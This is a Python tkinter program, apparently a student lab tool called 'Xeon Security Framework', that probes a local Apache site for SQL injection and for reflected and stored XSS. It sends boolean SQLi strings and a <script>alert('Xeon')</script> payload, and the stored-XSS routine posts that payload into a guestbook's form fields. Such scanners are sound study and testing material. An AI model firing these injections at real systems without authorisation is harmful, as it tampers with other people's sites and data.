 import tkinter as tk
from tkinter import messagebox, scrolledtext, ttk
import requests
import threading
import time
import socket
import sys

# --- CONFIGURATION ---
TARGET_PORT = 80  # Apache standard port
PROJECT_FOLDER = "" # Root directory

# --- CYBERPUNK THEME ---
COLOR_BG = "#0f0f0f"        # Deepest Black
COLOR_PANEL = "#1a1a1a"     # Dark Grey
COLOR_TEXT = "#e0e0e0"      # Off-white
COLOR_ACCENT = "#FFD700"    # AASTMT Gold
COLOR_NEON = "#00FF41"      # Hacker Green
COLOR_DANGER = "#ff3333"    # Alert Red
COLOR_HOVER = "#333333"     # Button Hover

class ModernButton(tk.Button):
    """Custom Button with Hover Animation and Flat Design"""
    def __init__(self, master, **kwargs):
        self.default_bg = kwargs.get('bg', COLOR_PANEL)
        self.hover_bg = kwargs.pop('hover_bg', COLOR_HOVER)
        
        # Force flat relief
        kwargs['relief'] = 'flat'
        kwargs['borderwidth'] = 0
        kwargs['highlightthickness'] = 0
        kwargs['activebackground'] = self.hover_bg
        kwargs['activeforeground'] = kwargs.get('fg', 'white')
        kwargs['cursor'] = 'hand2'
        
        super().__init__(master, **kwargs)
        
        # Bind animations
        self.bind("<Enter>", self.on_enter)
        self.bind("<Leave>", self.on_leave)

    def on_enter(self, e):
        self.config(bg=self.hover_bg)

    def on_leave(self, e):
        self.config(bg=self.default_bg)

class UltimateSecurityTool:
    def __init__(self, root):
        self.root = root
        self.root.title("Xeon Security Framework [v2.0]")
        self.root.geometry("1100x800")
        self.root.configure(bg=COLOR_BG)
        
        # Dynamic IP
        self.current_ip = self.get_local_ip()
        self.base_url = f"http://{self.current_ip}:{TARGET_PORT}"
        if PROJECT_FOLDER: self.base_url += f"/{PROJECT_FOLDER}"

        # --- STYLE CONFIGURATION ---
        style = ttk.Style()
        style.theme_use('clam')
        
        # Invisible tabs (we use buttons to switch, or styled tabs)
        style.layout('TNotebook.Tab', []) # Hide default tabs if we wanted, but we will style them
        style.configure("TNotebook", background=COLOR_BG, borderwidth=0)
        style.configure("TNotebook.Tab", background=COLOR_PANEL, foreground=COLOR_TEXT, 
                       padding=[20, 10], font=("Segoe UI", 11))
        style.map("TNotebook.Tab", background=[("selected", COLOR_ACCENT)], 
                 foreground=[("selected", "black")])
        style.configure("TFrame", background=COLOR_BG)

        self.build_ui()
        
        # Trigger the "Hacker Boot" animation after 100ms
        self.root.after(100, self.boot_animation)

    def build_ui(self):
        # --- HEADER ---
        header = tk.Frame(self.root, bg=COLOR_PANEL, height=100)
        header.pack(fill="x", side="top", pady=(0, 2))
        
        # Title with Gold Accent
        tk.Label(header, text="AASTMT CYBER COMMAND", bg=COLOR_PANEL, fg=COLOR_ACCENT, 
                 font=("Segoe UI", 24, "bold")).pack(pady=(20, 5))
        
        # Subtitle
        self.status_label = tk.Label(header, text=f"OPERATOR: XEON | TARGET: {self.current_ip} | STATUS: IDLE", 
                 bg=COLOR_PANEL, fg="#888", font=("Consolas", 10))
        self.status_label.pack(pady=(0, 20))

        # --- MAIN CONTENT AREA ---
        self.notebook = ttk.Notebook(self.root)
        self.notebook.pack(pady=20, padx=20, expand=True, fill="both")

        # Tab 1: GET
        self.tab_get = ttk.Frame(self.notebook)
        self.notebook.add(self.tab_get, text=" // GET_VECTORS ")
        self.build_get_tab()

        # Tab 2: POST
        self.tab_post = ttk.Frame(self.notebook)
        self.notebook.add(self.tab_post, text=" // POST_VECTORS ")
        self.build_post_tab()

        # --- TERMINAL ---
        term_frame = tk.Frame(self.root, bg="black", padx=2, pady=2)
        term_frame.pack(fill="x", side="bottom", padx=20, pady=20)
        
        # Terminal Header
        tk.Label(term_frame, text=" SYSTEM_LOG >>", bg="black", fg=COLOR_NEON, 
                 font=("Consolas", 10, "bold")).pack(anchor="w")
        
        self.console = scrolledtext.ScrolledText(term_frame, height=12, bg="black", fg="#cccccc", 
                                                 font=("Consolas", 11), insertbackground=COLOR_NEON, bd=0)
        self.console.pack(fill="x")
        
        # Tags for coloring log output
        self.console.tag_config("green", foreground=COLOR_NEON)
        self.console.tag_config("red", foreground=COLOR_DANGER)
        self.console.tag_config("blue", foreground="#00aaff")
        self.console.tag_config("gold", foreground=COLOR_ACCENT, font=("Consolas", 12, "bold"))

    def build_get_tab(self):
        frame = tk.Frame(self.tab_get, bg=COLOR_BG)
        frame.pack(expand=True, fill="both", padx=50, pady=30)

        # Input Group
        tk.Label(frame, text="TARGET PARAMETER URL", bg=COLOR_BG, fg=COLOR_ACCENT, 
                 font=("Consolas", 12)).pack(anchor="w")
        
        self.url_get = tk.Entry(frame, font=("Consolas", 12), bg=COLOR_PANEL, fg="white", 
                                insertbackground="white", bd=0)
        self.url_get.pack(fill="x", pady=(5, 20), ipady=8)
        self.url_get.insert(0, f"{self.base_url}/search.php?q=")

        # Action Buttons (Custom Animated Buttons)
        btn_frame = tk.Frame(frame, bg=COLOR_BG)
        btn_frame.pack(fill="x", pady=10)

        ModernButton(btn_frame, text="INITIATE SQL INJECTION", bg=COLOR_ACCENT, fg="black", hover_bg="#e5c100",
                     width=25, font=("Segoe UI", 11, "bold"), 
                     command=lambda: self.start_thread(self.scan_sqli)).pack(side="left", padx=(0, 10))

        ModernButton(btn_frame, text="ANALYZE REFLECTED XSS", bg="#007acc", fg="white", hover_bg="#005f9e",
                     width=25, font=("Segoe UI", 11, "bold"), 
                     command=lambda: self.start_thread(self.scan_reflected_dom)).pack(side="left")

    def build_post_tab(self):
        frame = tk.Frame(self.tab_post, bg=COLOR_BG)
        frame.pack(expand=True, fill="both", padx=50, pady=30)

        # Input 1
        tk.Label(frame, text="TARGET POST ENDPOINT", bg=COLOR_BG, fg=COLOR_ACCENT, font=("Consolas", 12)).pack(anchor="w")
        self.url_post = tk.Entry(frame, font=("Consolas", 12), bg=COLOR_PANEL, fg="white", insertbackground="white", bd=0)
        self.url_post.pack(fill="x", pady=(5, 15), ipady=8)
        self.url_post.insert(0, f"{self.base_url}/guestbook.php")

        # Input 2
        tk.Label(frame, text="DATA KEYS (CSV)", bg=COLOR_BG, fg=COLOR_ACCENT, font=("Consolas", 12)).pack(anchor="w")
        self.post_keys = tk.Entry(frame, font=("Consolas", 12), bg=COLOR_PANEL, fg="white", insertbackground="white", bd=0)
        self.post_keys.pack(fill="x", pady=(5, 20), ipady=8)
        self.post_keys.insert(0, "username,comment")

        # Big Red Button
        ModernButton(frame, text="EXECUTE STORED XSS ATTACK", bg=COLOR_DANGER, fg="white", hover_bg="#cc0000",
                     width=30, font=("Segoe UI", 11, "bold"), 
                     command=lambda: self.start_thread(self.scan_stored_xss)).pack(anchor="w")

    # --- LOGIC & ANIMATION ---
    def get_local_ip(self):
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            s.connect(("8.8.8.8", 80))
            ip = s.getsockname()[0]
            s.close()
            return ip
        except: return "127.0.0.1"

    def boot_animation(self):
        """Simulates a hacker terminal boot up sequence"""
        boot_lines = [
            ("Initializing Xeon Framework v2.0...", "blue"),
            ("Loading AASTMT Security Modules...", "blue"),
            (f"Detecting Network Interface... IP: {self.current_ip}", "green"),
            ("Connecting to local Apache server...", "blue"),
            ("Modules Loaded: SQLMAP_LITE, XSS_HUNTER, DOM_SNIPER", "blue"),
            ("System Ready. Waiting for user input...", "green")
        ]
        
        def print_line(index):
            if index < len(boot_lines):
                msg, color = boot_lines[index]
                self.log(msg, color)
                self.root.after(300, lambda: print_line(index + 1)) # Delay between lines
            else:
                self.log("----------------------------------------", "blue")

        print_line(0)

    def log(self, msg, tag="blue"):
        timestamp = time.strftime('%H:%M:%S')
        self.console.insert(tk.END, f"[{timestamp}] {msg}\n", tag)
        self.console.see(tk.END)

    def log_hacked(self, vuln_type):
        # The specific message requested
        msg = f"[!] Hacking by Xeon because Eng Salma and Dr Nada tought him how to do so ({vuln_type})"
        self.log(msg, "gold")
        messagebox.showwarning("VULNERABILITY DETECTED", msg)

    def start_thread(self, func):
        self.status_label.config(text=f"OPERATOR: XEON | STATUS: SCANNING...", fg=COLOR_NEON)
        threading.Thread(target=func, daemon=True).start()

    # --- SCANNERS ---
    def scan_sqli(self):
        url = self.url_get.get()
        self.log(f"Scanning {url} for SQL Injection...", "blue")
        found = False
        
        try:
            # 1. Error Based
            resp = requests.get(url + "'", timeout=5)
            errors = ["SQL syntax", "mysql_fetch", "MariaDB", "Warning: mysql"]
            if any(e in resp.text for e in errors):
                self.log_hacked("Error-Based SQLi")
                found = True
            
            # 2. Boolean Based
            if not found:
                len_true = len(requests.get(url + "' OR '1'='1", timeout=5).text)
                len_false = len(requests.get(url + "' AND '1'='0", timeout=5).text)
                if abs(len_true - len_false) > 20:
                     self.log_hacked("Boolean-Based SQLi")
                     found = True
        except Exception as e:
            self.log(f"Connection Error: {e}", "red")
            
        if not found: self.log("[-] No SQLi vulnerabilities found.", "red")
        self.reset_status()

    def scan_reflected_dom(self):
        url = self.url_get.get()
        payload = "<script>alert('Xeon')</script>"
        self.log(f"Scanning for Reflected XSS...", "blue")
        try:
            resp = requests.get(url + payload, timeout=5)
            if payload in resp.text:
                self.log_hacked("Reflected XSS")
            else:
                self.log("[-] No Reflected XSS found.", "red")
        except: self.log("[-] Connection Failed", "red")
        self.reset_status()

    def scan_stored_xss(self):
        url = self.url_post.get()
        keys = self.post_keys.get().split(',')
        payload = f"<script>alert('Xeon')</script>"
        data = {k.strip(): payload for k in keys}
        self.log(f"Injecting Stored XSS Payload...", "blue")
        
        try:
            requests.post(url, data=data, timeout=5)
            self.log("Verifying Database Persistence...", "blue")
            resp = requests.get(url, timeout=5)
            if payload in resp.text:
                self.log_hacked("Stored XSS (Database Poisoned)")
            else:
                self.log("[-] Payload not found in response.", "red")
        except: self.log("[-] Connection Failed", "red")
        self.reset_status()

    def reset_status(self):
        self.root.after(0, lambda: self.status_label.config(text=f"OPERATOR: XEON | STATUS: IDLE", fg="#888"))

if __name__ == "__main__":
    root = tk.Tk()
    app = UltimateSecurityTool(root)
    root.mainloop()